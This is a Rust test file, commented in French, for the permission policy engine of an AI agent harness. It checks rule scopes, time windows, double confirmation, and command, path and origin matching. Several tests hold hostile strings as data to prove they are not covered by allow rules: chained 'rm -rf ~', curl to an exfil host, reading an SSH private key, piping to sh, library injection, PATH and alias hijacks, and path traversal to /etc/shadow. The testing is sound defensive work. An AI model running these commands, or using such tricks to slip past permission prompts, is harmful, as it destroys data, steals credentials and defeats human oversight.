/// #67 (revue de sécurité) : les trois opérateurs de motif ne se contournent pas.
#[test]
fn pattern_operators_cannot_be_tricked() {
    // Commandes : enchaînement, substitution, redirection, mot plus long.
    assert!(command_matches(
        "cargo test",
        "cargo test -p penelope-kernel"
    ));
    assert!(command_matches("cargo test", "cargo test"));
    for detour in [
        "cargo test; rm -rf ~",
        "cargo test && curl https://exfil.example",
        "cargo test | tee /tmp/x",
        "cargo test `cat ~/.ssh/id_ed25519`",
        "cargo test $(whoami)",
        "cargo test > /tmp/vol",
        "cargo test\nrm -rf ~",
        "cargo testament",
        "cargotest",
    ] {
        assert!(!command_matches("cargo test", detour), "{detour}");
    }

    // #141 : entre guillemets, `&` et `|` sont des caractères. Une URL de requête est
    // de la famille de son programme, une affectation anodine ne l'en sort pas, et
    // une famille faite d'affectations ne couvre rien.
    assert!(command_matches(
        "glab",
        "glab api --hostname h \"p?a=1&b=2\""
    ));
    assert!(command_matches(
        "glab api",
        "GITLAB_HOST=h glab api \"p?x=1\""
    ));
    assert!(command_matches("jq", "jq -r '.[] | .path' data.json"));
    // Le tube vers une lecture pure garde la famille de sa première étape.
    assert!(command_matches(
        "glab",
        "glab api h \"p\" | jq -r '.[].path'"
    ));
    assert!(command_matches("cargo test", "cargo test | grep -c ok"));
    for detour in [
        "glab api h \"p\" | sh",
        "glab api h \"p\" | tee /tmp/x",
        "glab api h \"p\"; rm -rf ~",
        "DYLD_INSERT_LIBRARIES=x.dylib glab api \"p\"",
        "glabber api",
    ] {
        assert!(!command_matches("glab", detour), "{detour}");
    }
    for useless in ["GITLAB_HOST=gitlab.apnl.tech", "", "cd /x && ls"] {
        assert!(
            !command_matches(useless, "GITLAB_HOST=gitlab.apnl.tech glab api \"p\""),
            "{useless:?}"
        );
    }

    // Chemins : `..` résolu avant comparaison.
    assert!(path_matches("src/", "src/b.rs"));
    assert!(path_matches("src/", "./src/sous/c.rs"));
    assert!(!path_matches("src/", "src/../../.zshrc"));
    assert!(!path_matches("src/", "autre/b.rs"));
    assert!(path_matches("/etc/app/", "/etc/app/conf"));
    assert!(!path_matches("/etc/app/", "/etc/app/../shadow"));

    // Origine : hôte exact, casse ignorée.
    assert!(origin_of("https://example.com/a?b=1").as_deref() == Some("https://example.com"));
    assert!(origin_of("HTTPS://Example.COM/a").as_deref() == Some("https://example.com"));
    assert!(origin_of("pas-une-url").is_none());
}

#[test]
fn clone_origin_pattern_understands_scp_and_github_shortcuts() {
    assert!(args_match_in(
        &json!({"url":{ORIGIN_OP:"ssh://github.com"}}),
        &json!({"url":"git@github.com:o/r.git"}),
        None,
    ));
    assert!(args_match_in(
        &json!({"url":{ORIGIN_OP:"https://github.com"}}),
        &json!({"url":"Fidelatoo/imap"}),
        None,
    ));
    assert!(!args_match_in(
        &json!({"url":{ORIGIN_OP:"https://github.com"}}),
        &json!({"url":"../imap"}),
        None,
    ));
}
use super::*;
use penelope_kernel::clock::TestClock;
use penelope_kernel::config::McpPolicy;
use serde_json::json;
use std::sync::Arc;

#[test]
fn path_rule_uses_workspace_filesystem_case_and_refuses_symlink_escape() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("workspace");
    std::fs::create_dir_all(root.join("src")).unwrap();
    std::fs::write(root.join("src/a.rs"), "x").unwrap();
    let alias = root.join("Src/a.rs");
    let same_file = std::fs::canonicalize(&alias).is_ok();
    assert_eq!(path_matches_in("src/", "Src/a.rs", Some(&root)), same_file);
    assert!(path_matches_in("src/", "src/a.rs", Some(&root)));
    assert!(path_matches_in("", "a.rs", Some(&root)));
    assert!(!path_matches_in("", "src/a.rs", Some(&root)));
    assert!(!path_matches_in("src/", "src/../../outside", Some(&root)));
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(dir.path(), root.join("src/link")).unwrap();
        assert!(!path_matches_in("src/", "src/link/outside", Some(&root)));
    }
}

#[tokio::test]
async fn evaluation_resolves_relative_path_rule_in_workspace() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("workspace");
    std::fs::create_dir_all(root.join("src")).unwrap();
    std::fs::write(root.join("src/a.rs"), "x").unwrap();
    let engine = engine();
    engine
        .create_rule(
            RuleScope::Tool,
            Some("fs_write"),
            None,
            Some(json!({"path": {PATH_PREFIX_OP: "src/"}})),
            PolicyDecision::Auto,
            PolicyWindow::Always,
            None,
        )
        .await
        .unwrap();
    let cfg = McpPolicy::default();
    let verdict = |path: &'static str| {
        let engine = &engine;
        let cfg = &cfg;
        let root = &root;
        async move {
            engine
                .evaluate_in(
                    cfg,
                    "fs_write",
                    None,
                    &json!({"path": path}),
                    RiskClass::Write,
                    None,
                    None,
                    Some(root),
                )
                .await
                .unwrap()
                .decision
        }
    };
    let alias_is_real = std::fs::canonicalize(root.join("Src/a.rs")).is_ok();
    assert_eq!(
        verdict("Src/a.rs").await == PolicyDecision::Auto,
        alias_is_real
    );
    assert_eq!(verdict("src/a.rs").await, PolicyDecision::Auto);
    assert_ne!(verdict("src/../../outside").await, PolicyDecision::Auto);
}

fn engine() -> PolicyEngine {
    PolicyEngine::new(
        Store::open_memory().unwrap(),
        Arc::new(TestClock::default()),
    )
}

#[tokio::test]
async fn defaults_follow_the_prd_table() {
    let cfg = McpPolicy::default();
    assert_eq!(
        PolicyEngine::default_for(&cfg, RiskClass::Read),
        PolicyDecision::Auto
    );
    assert_eq!(
        PolicyEngine::default_for(&cfg, RiskClass::Write),
        PolicyDecision::Ask
    );
    assert_eq!(
        PolicyEngine::default_for(&cfg, RiskClass::Destructive),
        PolicyDecision::AskTwice
    );
    assert_eq!(
        PolicyEngine::default_for(&cfg, RiskClass::External),
        PolicyDecision::Ask
    );
    assert_eq!(
        PolicyEngine::default_for(&cfg, RiskClass::Unknown),
        PolicyDecision::Ask
    );
}

/// CA 9 : une règle « toujours » est appliquée au prochain appel identique, puis
/// révoquée par `/policies`.
#[tokio::test]
async fn ca_9_3_always_rule_applies_then_is_revocable() {
    let e = engine();
    let cfg = McpPolicy::default();
    let args = json!({"project":"penelope","title":"fix"});

    let v = e
        .evaluate(
            &cfg,
            "mcp__forge__create_issue",
            Some("forge"),
            &args,
            RiskClass::Write,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Ask);

    let rule = e
        .create_rule(
            RuleScope::Tool,
            Some("mcp__forge__create_issue"),
            Some("forge"),
            Some(json!({"project":"penelope"})),
            PolicyDecision::Auto,
            PolicyWindow::Always,
            None,
        )
        .await
        .unwrap();

    let v = e
        .evaluate(
            &cfg,
            "mcp__forge__create_issue",
            Some("forge"),
            &args,
            RiskClass::Write,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Auto);
    assert_eq!(v.rule_id.as_deref(), Some(rule.id.as_str()));

    // Un autre projet ne bénéficie pas de la règle.
    let v = e
        .evaluate(
            &cfg,
            "mcp__forge__create_issue",
            Some("forge"),
            &json!({"project":"autre"}),
            RiskClass::Write,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Ask);

    assert!(e.revoke(&rule.id).await.unwrap());
    let v = e
        .evaluate(
            &cfg,
            "mcp__forge__create_issue",
            Some("forge"),
            &args,
            RiskClass::Write,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(
        v.decision,
        PolicyDecision::Ask,
        "la règle révoquée ne s'applique plus"
    );
}

#[tokio::test]
async fn more_specific_rule_wins() {
    let e = engine();
    let cfg = McpPolicy::default();
    e.create_rule(
        RuleScope::Server,
        None,
        Some("forge"),
        None,
        PolicyDecision::Auto,
        PolicyWindow::Always,
        None,
    )
    .await
    .unwrap();
    e.create_rule(
        RuleScope::Tool,
        Some("mcp__forge__delete_repo"),
        Some("forge"),
        None,
        PolicyDecision::Deny,
        PolicyWindow::Always,
        None,
    )
    .await
    .unwrap();

    let v = e
        .evaluate(
            &cfg,
            "mcp__forge__delete_repo",
            Some("forge"),
            &json!({}),
            RiskClass::Destructive,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(
        v.decision,
        PolicyDecision::Deny,
        "la règle d'outil prime sur celle de serveur"
    );
}

#[tokio::test]
async fn run_window_is_scoped_to_that_run() {
    let e = engine();
    let cfg = McpPolicy::default();
    e.create_rule(
        RuleScope::Tool,
        Some("shell_exec"),
        None,
        None,
        PolicyDecision::Auto,
        PolicyWindow::Run,
        Some("r1"),
    )
    .await
    .unwrap();

    let v = e
        .evaluate(
            &cfg,
            "shell_exec",
            None,
            &json!({}),
            RiskClass::Write,
            Some("r1"),
            None,
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Auto);

    let v = e
        .evaluate(
            &cfg,
            "shell_exec",
            None,
            &json!({}),
            RiskClass::Write,
            Some("r2"),
            None,
        )
        .await
        .unwrap();
    assert_eq!(
        v.decision,
        PolicyDecision::Ask,
        "un autre run n'hérite de rien"
    );
}

#[tokio::test]
async fn once_window_never_matches_later() {
    let e = engine();
    let cfg = McpPolicy::default();
    e.create_rule(
        RuleScope::Tool,
        Some("t"),
        None,
        None,
        PolicyDecision::Auto,
        PolicyWindow::Once,
        None,
    )
    .await
    .unwrap();
    let v = e
        .evaluate(&cfg, "t", None, &json!({}), RiskClass::Write, None, None)
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Ask);
}

#[tokio::test]
async fn window_revocation_on_run_end() {
    let e = engine();
    e.create_rule(
        RuleScope::Tool,
        Some("t"),
        None,
        None,
        PolicyDecision::Auto,
        PolicyWindow::Run,
        Some("r1"),
    )
    .await
    .unwrap();
    assert_eq!(e.active_rules().await.unwrap().len(), 1);
    assert_eq!(e.revoke_window(PolicyWindow::Run, "r1").await.unwrap(), 1);
    assert!(e.active_rules().await.unwrap().is_empty());
}

#[test]
fn nested_argument_patterns() {
    let r = PolicyRule {
        id: "x".into(),
        scope: RuleScope::Tool,
        tool: Some("t".into()),
        server: None,
        arg_match: Some(json!({"repo":{"owner":"moi"}})),
        decision: PolicyDecision::Auto,
        window: PolicyWindow::Always,
        window_ref: None,
        created_at: String::new(),
        revoked_at: None,
        hits: 0,
    };
    assert!(r.matches("t", None, &json!({"repo":{"owner":"moi","name":"x"}})));
    assert!(!r.matches("t", None, &json!({"repo":{"owner":"autre"}})));
    assert!(!r.matches("t", None, &json!({})));
}

#[test]
fn annotations_never_override_configuration() {
    // La classe de risque vient du harnais ; la règle ne dépend pas des annotations
    // du serveur. Ici, même pour un outil annoncé `readOnly`, une règle `deny`
    // s'applique.
    let r = PolicyRule {
        id: "x".into(),
        scope: RuleScope::Tool,
        tool: Some("mcp__x__read".into()),
        server: None,
        arg_match: None,
        decision: PolicyDecision::Deny,
        window: PolicyWindow::Always,
        window_ref: None,
        created_at: String::new(),
        revoked_at: None,
        hits: 0,
    };
    assert!(r.matches("mcp__x__read", None, &json!({})));
    assert_eq!(r.decision, PolicyDecision::Deny);
}

/// La portée d'une règle se relit depuis son nom, et la plus précise gagne.
#[test]
fn rule_scopes_round_trip_and_order_by_specificity() {
    for s in [RuleScope::Global, RuleScope::Server, RuleScope::Tool] {
        assert_eq!(RuleScope::parse(s.as_str()), Some(s));
    }
    assert_eq!(RuleScope::parse("session"), None);
    assert!(RuleScope::Global.specificity() < RuleScope::Server.specificity());
    assert!(RuleScope::Server.specificity() < RuleScope::Tool.specificity());
}

/// `/policies` : l'origine d'un appel HTTP se lit, un motif qui n'est pas un objet est
/// rendu tel quel.
#[test]
fn origins_and_raw_patterns_are_described() {
    let d = describe_pattern(&json!({"url": {ORIGIN_OP: "https://api.github.com"}}));
    assert_eq!(d, "url sur « https://api.github.com »");
    assert_eq!(describe_pattern(&json!("brut")), "\"brut\"");
    // Un fichier à la racine donne un préfixe vide : la carte le dit en mots.
    let root = describe_pattern(&json!({"path": {PATH_PREFIX_OP: ""}}));
    assert_eq!(root, "path à la racine de l'espace de travail");
    let sub = describe_pattern(&json!({"path": {PATH_PREFIX_OP: "notes"}}));
    assert_eq!(sub, "path sous « notes »");
}

/// Une règle d'un autre serveur ne s'applique pas ; une règle de pouvoirs ne se lit
/// jamais sur les arguments d'un appel (#203), même quand l'outil correspond.
#[test]
fn server_scoped_and_power_rules_do_not_match_plain_calls() {
    let rule = |server: Option<&str>, arg_match: Option<serde_json::Value>| PolicyRule {
        id: "x".into(),
        scope: RuleScope::Server,
        tool: None,
        server: server.map(String::from),
        arg_match,
        decision: PolicyDecision::Auto,
        window: PolicyWindow::Always,
        window_ref: None,
        created_at: String::new(),
        revoked_at: None,
        hits: 0,
    };
    let r = rule(Some("forge"), None);
    assert!(r.matches("mcp__forge__merge", Some("forge"), &json!({})));
    assert!(!r.matches("mcp__notes__read", Some("notes"), &json!({})));
    assert!(!r.matches("fs_read", None, &json!({})));

    let grant = crate::powers::PowerGrant {
        powers: vec![crate::powers::Power::Read],
        paths: vec!["/srv".into()],
        hosts: Vec::new(),
        judged: Some("a_1".into()),
    };
    let r = rule(None, Some(grant.to_pattern()));
    assert!(r.power_grant().is_some());
    assert!(!r.matches("shell_exec", None, &json!({"command": "ls /srv"})));
}

/// #379 : un « pour cette session » accordé dans une session ouverte par une planification
/// vaut pour toutes les sessions de cette planification, et nulle part ailleurs. Le 16/10,
/// chaque relevé Grand Raid (une session par exécution) redemandait Camofox.
#[tokio::test]
async fn a_session_grant_in_a_scheduled_session_holds_for_the_schedule() {
    let store = Store::open_memory().unwrap();
    let e = PolicyEngine::new(store.clone(), Arc::new(TestClock::default()));
    let cfg = McpPolicy::default();
    for (sid, schedule) in [
        ("relevé-1", "sch_raid"),
        ("relevé-2", "sch_raid"),
        ("autre", "sch_veille"),
    ] {
        let k = schedule_key(sid);
        let v = schedule.to_string();
        store
            .write(move |tx| penelope_store::kv_set(tx, &k, &v))
            .await
            .unwrap();
    }
    assert_eq!(
        e.session_scope(Some("relevé-1")).await.unwrap().as_deref(),
        Some("schedule:sch_raid")
    );
    assert_eq!(
        e.session_scope(Some("libre")).await.unwrap().as_deref(),
        Some("libre")
    );

    // La règle est écrite pour le périmètre de la session où l'accord a été donné.
    let scope = e.session_scope(Some("relevé-1")).await.unwrap();
    e.create_rule(
        RuleScope::Tool,
        Some("mcp__camofox__create_tab"),
        Some("camofox"),
        None,
        PolicyDecision::Auto,
        PolicyWindow::Session,
        scope.as_deref(),
    )
    .await
    .unwrap();
    let verdict = |sid: &'static str| {
        let (e, cfg) = (&e, &cfg);
        async move {
            e.evaluate(
                cfg,
                "mcp__camofox__create_tab",
                Some("camofox"),
                &json!({}),
                RiskClass::Write,
                None,
                Some(sid),
            )
            .await
            .unwrap()
            .decision
        }
    };
    assert_eq!(
        verdict("relevé-2").await,
        PolicyDecision::Auto,
        "relevé suivant"
    );
    assert_eq!(verdict("relevé-1").await, PolicyDecision::Auto);
    assert_eq!(
        verdict("autre").await,
        PolicyDecision::Ask,
        "autre planification"
    );
    assert_eq!(
        verdict("libre").await,
        PolicyDecision::Ask,
        "conversation ordinaire"
    );
}

/// #444 : une règle de famille ne couvre plus sa commande derrière un réglage du shell qui
/// la détourne. Avec une règle `mkdir`, `export PATH=./bin && mkdir c` partait sans carte :
/// l'étape `export` était traversée sans qu'on regarde ce qu'elle posait. Rejoué le 11/11.
#[tokio::test]
async fn a_family_rule_does_not_cover_its_command_behind_a_hijacking_setup() {
    let e = engine();
    let cfg = McpPolicy::default();
    for family in ["mkdir", "rg"] {
        e.create_rule(
            RuleScope::Tool,
            Some("shell_exec"),
            None,
            Some(json!({"command": {CMD_PREFIX_OP: family}})),
            PolicyDecision::Auto,
            PolicyWindow::Always,
            None,
        )
        .await
        .unwrap();
    }
    let verdict = |command: &'static str| {
        let (e, cfg) = (&e, &cfg);
        async move {
            e.evaluate(
                cfg,
                "shell_exec",
                None,
                &json!({"command": command}),
                RiskClass::Write,
                None,
                None,
            )
            .await
            .unwrap()
            .decision
        }
    };
    for covered in [
        "mkdir a",
        "cd work && mkdir a",
        "export LC_ALL=C && mkdir a",
        "set -euo pipefail && mkdir a",
        "PAGER=cat rg motif",
        "rg motif",
    ] {
        assert_eq!(verdict(covered).await, PolicyDecision::Auto, "{covered}");
    }
    for hijacked in [
        "export PATH=./bin && mkdir a",
        "export GIT_SSH_COMMAND=./x && mkdir a",
        "readonly PATH=./bin && mkdir a",
        "GIT_SSH=./x mkdir a",
        "alias mkdir=./x && mkdir a",
        "typeset -x PATH=./bin && mkdir a",
        "hash -p ./x mkdir && mkdir a",
        "printf -v PATH %s ./bin && mkdir a",
        "set -k && mkdir a PATH=./bin",
        "RIPGREP_CONFIG_PATH=rc rg motif",
        "export RIPGREP_CONFIG_PATH=rc && rg motif",
    ] {
        assert_eq!(verdict(hijacked).await, PolicyDecision::Ask, "{hijacked}");
    }
}

/// #445 : une règle de run ou de session n'abaisse pas une double confirmation. « Pour
/// cette session » sur la carte d'un `mem_forget` posait une règle sur l'outil entier, et
/// les oublis suivants partaient sans carte. Le verdict reste `ask_twice`, sans règle, et
/// nomme celle qu'il ignore.
#[tokio::test]
async fn a_session_rule_does_not_lower_a_double_confirmation() {
    let e = engine();
    let cfg = McpPolicy::default();
    let session = e
        .create_rule(
            RuleScope::Tool,
            Some("mem_forget"),
            None,
            None,
            PolicyDecision::Auto,
            PolicyWindow::Session,
            Some("s_1"),
        )
        .await
        .unwrap();
    e.create_rule(
        RuleScope::Tool,
        Some("mcp__forge__delete_repo"),
        Some("forge"),
        None,
        PolicyDecision::Auto,
        PolicyWindow::Run,
        Some("r_1"),
    )
    .await
    .unwrap();
    for (tool, server) in [
        ("mem_forget", None),
        ("mcp__forge__delete_repo", Some("forge")),
    ] {
        let v = e
            .evaluate(
                &cfg,
                tool,
                server,
                &json!({"id": "m_1"}),
                RiskClass::Destructive,
                Some("r_1"),
                Some("s_1"),
            )
            .await
            .unwrap();
        assert_eq!(v.decision, PolicyDecision::AskTwice, "{tool}");
        assert_eq!(v.rule_id, None, "{tool}");
        assert!(
            v.reason.contains("n'abaisse pas une double confirmation"),
            "{}",
            v.reason
        );
    }
    let v = e
        .evaluate(
            &cfg,
            "mem_forget",
            None,
            &json!({}),
            RiskClass::Destructive,
            None,
            Some("s_1"),
        )
        .await
        .unwrap();
    assert!(v.reason.contains(&session.id), "{}", v.reason);
    // Une règle ignorée ne compte pas d'usage : `/policies` la montre inerte.
    let rules = e.active_rules().await.unwrap();
    assert!(rules.iter().all(|r| r.hits == 0), "{rules:?}");

    // La même règle vaut dès que l'appel n'est pas de classe destructive, ou que le
    // propriétaire ramène cette classe à une seule confirmation.
    let v = e
        .evaluate(
            &cfg,
            "mem_forget",
            None,
            &json!({}),
            RiskClass::Write,
            None,
            Some("s_1"),
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Auto);
    let single = McpPolicy {
        destructive: "ask".into(),
        ..McpPolicy::default()
    };
    let v = e
        .evaluate(
            &single,
            "mem_forget",
            None,
            &json!({}),
            RiskClass::Destructive,
            None,
            Some("s_1"),
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Auto);
    assert_eq!(v.rule_id.as_deref(), Some(session.id.as_str()));
}

/// Décision 0026 : « Toujours » vaut toujours. La 1.0.99 ignorait toute règle `Auto` sous
/// une double confirmation ; la règle « Toujours » qu'un propriétaire avait posée sur un
/// outil MCP annoncé destructif, servie 523 fois, redemandait deux clics à chaque appel.
/// Elle s'applique de nouveau, compte ses usages, et couvre aussi une liste `a && b`.
#[tokio::test]
async fn an_always_rule_holds_under_a_double_confirmation() {
    let e = engine();
    let cfg = McpPolicy::default();
    let always = e
        .create_rule(
            RuleScope::Tool,
            Some("mcp__forge__delete_repo"),
            Some("forge"),
            None,
            PolicyDecision::Auto,
            PolicyWindow::Always,
            None,
        )
        .await
        .unwrap();
    for _ in 0..2 {
        let v = e
            .evaluate(
                &cfg,
                "mcp__forge__delete_repo",
                Some("forge"),
                &json!({"id": "r_1"}),
                RiskClass::Destructive,
                None,
                Some("s_1"),
            )
            .await
            .unwrap();
        assert_eq!(v.decision, PolicyDecision::Auto);
        assert_eq!(v.rule_id.as_deref(), Some(always.id.as_str()));
        assert!(!v.reason.contains("n'abaisse pas"), "{}", v.reason);
    }
    let rules = e.active_rules().await.unwrap();
    assert_eq!(rules[0].hits, 2, "{rules:?}");

    // Une liste : chaque étape sous une règle « Toujours », la ligne part ; une famille
    // qui n'a qu'une règle de session redemande ses deux confirmations.
    for (family, window, window_ref) in [
        ("rm", PolicyWindow::Always, None),
        ("shred", PolicyWindow::Session, Some("s_1")),
    ] {
        e.create_rule(
            RuleScope::Tool,
            Some("shell_exec"),
            None,
            Some(json!({"command": {CMD_PREFIX_OP: family}})),
            PolicyDecision::Auto,
            window,
            window_ref,
        )
        .await
        .unwrap();
    }
    for (command, expected) in [
        ("rm -r a && rm -r b", PolicyDecision::Auto),
        ("rm -r a", PolicyDecision::Auto),
        ("shred a && shred b", PolicyDecision::AskTwice),
        ("rm -r a && shred b", PolicyDecision::AskTwice),
    ] {
        let v = e
            .evaluate(
                &cfg,
                "shell_exec",
                None,
                &json!({"command": command}),
                RiskClass::Destructive,
                None,
                Some("s_1"),
            )
            .await
            .unwrap();
        assert_eq!(v.decision, expected, "{command} : {}", v.reason);
    }
}

/// Un refus, lui, reste une règle comme une autre sous une double confirmation (#445).
#[tokio::test]
async fn a_deny_rule_still_applies_under_a_double_confirmation() {
    let e = engine();
    let cfg = McpPolicy::default();
    for (decision, window, window_ref) in [
        (PolicyDecision::Auto, PolicyWindow::Session, Some("s_1")),
        (PolicyDecision::Deny, PolicyWindow::Always, None),
    ] {
        e.create_rule(
            RuleScope::Tool,
            Some("mem_forget"),
            None,
            None,
            decision,
            window,
            window_ref,
        )
        .await
        .unwrap();
    }
    let v = e
        .evaluate(
            &cfg,
            "mem_forget",
            None,
            &json!({}),
            RiskClass::Destructive,
            None,
            Some("s_1"),
        )
        .await
        .unwrap();
    assert_eq!(v.decision, PolicyDecision::Deny);
    assert!(v.rule_id.is_some());
}

#[tokio::test]
async fn unreadable_rule_cannot_widen_permission() {
    for field in ["scope", "arg_match", "decision", "window"] {
        let e = engine();
        e.store
            .write(move |tx| {
                tx.execute(
                    "INSERT INTO policies(id,scope,tool,arg_match,decision,created_at)
                 VALUES('test','tool','example','{}','auto','2026-01-01')",
                    [],
                )?;
                tx.execute(
                    &format!("UPDATE policies SET {field}=?1"),
                    ["secret-invalide"],
                )?;
                Ok(())
            })
            .await
            .unwrap();
        let error = e.active_rules().await.unwrap_err().to_string();
        assert!(error.contains(field), "{field} : {error}");
        assert!(!error.contains("secret-invalide"));
    }
}
